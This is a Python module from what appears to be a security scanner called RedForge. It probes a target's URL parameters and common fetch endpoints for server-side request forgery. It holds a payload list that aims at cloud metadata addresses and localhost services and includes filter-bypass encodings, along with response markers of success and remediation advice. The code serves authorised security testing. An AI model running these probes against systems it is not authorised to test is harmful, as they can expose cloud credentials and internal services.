"""
RedForge — SSRF Module
Tests whether server-side requests can be redirected to internal/metadata endpoints.
OWASP A10:2021 — Server-Side Request Forgery
"""

from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

from backend.core.plugin_loader import BaseModule


# SSRF test payloads targeting common internal services
SSRF_PAYLOADS = [
    # Cloud metadata endpoints
    ("http://169.254.169.254/latest/meta-data/", "AWS Metadata", "aws_metadata"),
    ("http://169.254.169.254/computeMetadata/v1/", "GCP Metadata", "gcp_metadata"),
    ("http://169.254.169.254/metadata/instance", "Azure Metadata", "azure_metadata"),
    # Internal services
    ("http://127.0.0.1:80/", "Localhost HTTP", "localhost"),
    ("http://127.0.0.1:8080/", "Localhost 8080", "localhost_alt"),
    ("http://127.0.0.1:3306/", "MySQL", "mysql"),
    ("http://127.0.0.1:6379/", "Redis", "redis"),
    ("http://[::1]/", "IPv6 Localhost", "ipv6_localhost"),
    ("http://0.0.0.0/", "All Interfaces", "all_interfaces"),
    # Bypass attempts
    ("http://127.1/", "Short Localhost", "short_localhost"),
    ("http://0177.0.0.1/", "Octal Localhost", "octal_localhost"),
    ("http://2130706433/", "Decimal Localhost", "decimal_localhost"),
    ("http://localhost/", "Localhost Name", "localhost_name"),
]

# Parameters commonly used for SSRF
SSRF_PARAMS = ["url", "uri", "link", "src", "source", "dest", "redirect", "target",
               "rurl", "feed", "host", "site", "page", "path", "file", "document",
               "proxy", "callback", "next", "return_url", "continue", "img", "image"]

# Indicators that SSRF was successful
SSRF_INDICATORS = [
    "ami-id", "instance-id", "instance-type",  # AWS metadata
    "computeMetadata",  # GCP metadata
    "Microsoft.Compute",  # Azure metadata
    "root:x:0:0", "daemon:x:",  # /etc/passwd
    "+OK", "+PONG",  # Redis
]


class SSRFModule(BaseModule):
    MODULE_NAME = "ssrf"
    MODULE_CATEGORY = "Server-Side Request Forgery"
    MODULE_DESCRIPTION = "Tests whether server-side requests can be redirected to internal/metadata endpoints"
    OWASP_MAPPING = "A10:2021 Server-Side Request Forgery"
    DEFAULT_SEVERITY = "critical"

    async def run(self, target_url: str, config: dict | None = None) -> list[dict]:
        self.status = "running"
        self._log(f"Starting SSRF scan against {target_url}")

        parsed = urlparse(target_url)
        params = parse_qs(parsed.query)

        # Find SSRF-susceptible parameters
        ssrf_candidates = []
        for param_name, values in params.items():
            param_lower = param_name.lower()
            if any(s in param_lower for s in SSRF_PARAMS):
                ssrf_candidates.append(param_name)
            elif values and (values[0].startswith("http") or "/" in values[0]):
                ssrf_candidates.append(param_name)

        if not ssrf_candidates:
            self._log("No URL-type parameters found — testing common SSRF endpoints")
            await self._test_common_ssrf_endpoints(target_url)
        else:
            total = len(ssrf_candidates) * len(SSRF_PAYLOADS)
            completed = 0

            for param_name in ssrf_candidates:
                self._log(f"Testing parameter '{param_name}' for SSRF")

                for payload_url, label, payload_id in SSRF_PAYLOADS:
                    injected_params = dict(params)
                    injected_params[param_name] = [payload_url]
                    test_url = urlunparse(parsed._replace(query=urlencode(injected_params, doseq=True)))

                    try:
                        response = await self.request_engine.get(test_url)
                        body = response.text.lower()

                        for indicator in SSRF_INDICATORS:
                            if indicator.lower() in body:
                                severity = "critical" if "metadata" in payload_id else "high"
                                self.add_finding(
                                    title=f"SSRF via '{param_name}' — {label} Accessible",
                                    description=(
                                        f"Parameter '{param_name}' is vulnerable to Server-Side Request Forgery. "
                                        f"The server fetched the internal URL '{payload_url}' and the response "
                                        f"contains internal data (indicator: '{indicator}'). "
                                        f"{'This can expose cloud instance credentials and metadata.' if 'metadata' in payload_id else ''}"
                                    ),
                                    severity=severity,
                                    evidence={
                                        "parameter": param_name,
                                        "payload_url": payload_url,
                                        "label": label,
                                        "indicator_found": indicator,
                                        "request": f"GET {test_url}",
                                        "response_preview": response.text[:1000],
                                    },
                                    remediation=(
                                        "Validate and sanitize all URLs used for server-side requests. "
                                        "Implement an allow-list of permitted domains/IPs. "
                                        "Block requests to private IP ranges (10.x, 172.16-31.x, 192.168.x, 127.x, 169.254.x). "
                                        "Use a dedicated egress proxy for outbound requests. "
                                        "Disable unnecessary URL schemes (file://, gopher://, etc.)."
                                    ),
                                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N",
                                )
                                break

                    except Exception:
                        pass

                    completed += 1
                    self.update_progress(completed / total)

        self.status = "completed"
        self.update_progress(1.0)
        self._log(f"SSRF scan complete — {len(self.findings)} findings")
        return self.findings

    async def _test_common_ssrf_endpoints(self, target_url: str):
        """Test common URL-fetching API endpoints."""
        parsed = urlparse(target_url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        endpoints = [
            ("/api/fetch?url={}", "GET"),
            ("/api/proxy?url={}", "GET"),
            ("/api/preview?url={}", "GET"),
            ("/api/webhook?callback={}", "GET"),
        ]

        for endpoint, method in endpoints:
            for payload_url, label, payload_id in SSRF_PAYLOADS[:4]:  # Test top 4
                test_url = f"{base}{endpoint.format(payload_url)}"
                try:
                    response = await self.request_engine.get(test_url)
                    for indicator in SSRF_INDICATORS:
                        if indicator.lower() in response.text.lower():
                            self.add_finding(
                                title=f"SSRF on Endpoint {endpoint.split('?')[0]} — {label}",
                                description=f"API endpoint accepts URL parameters and fetched internal resource '{payload_url}'.",
                                severity="critical",
                                evidence={"endpoint": endpoint, "payload": payload_url, "indicator": indicator},
                                remediation="Implement URL validation with an allow-list approach. Block internal IP ranges.",
                                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N",
                            )
                            return
                except Exception:
                    continue
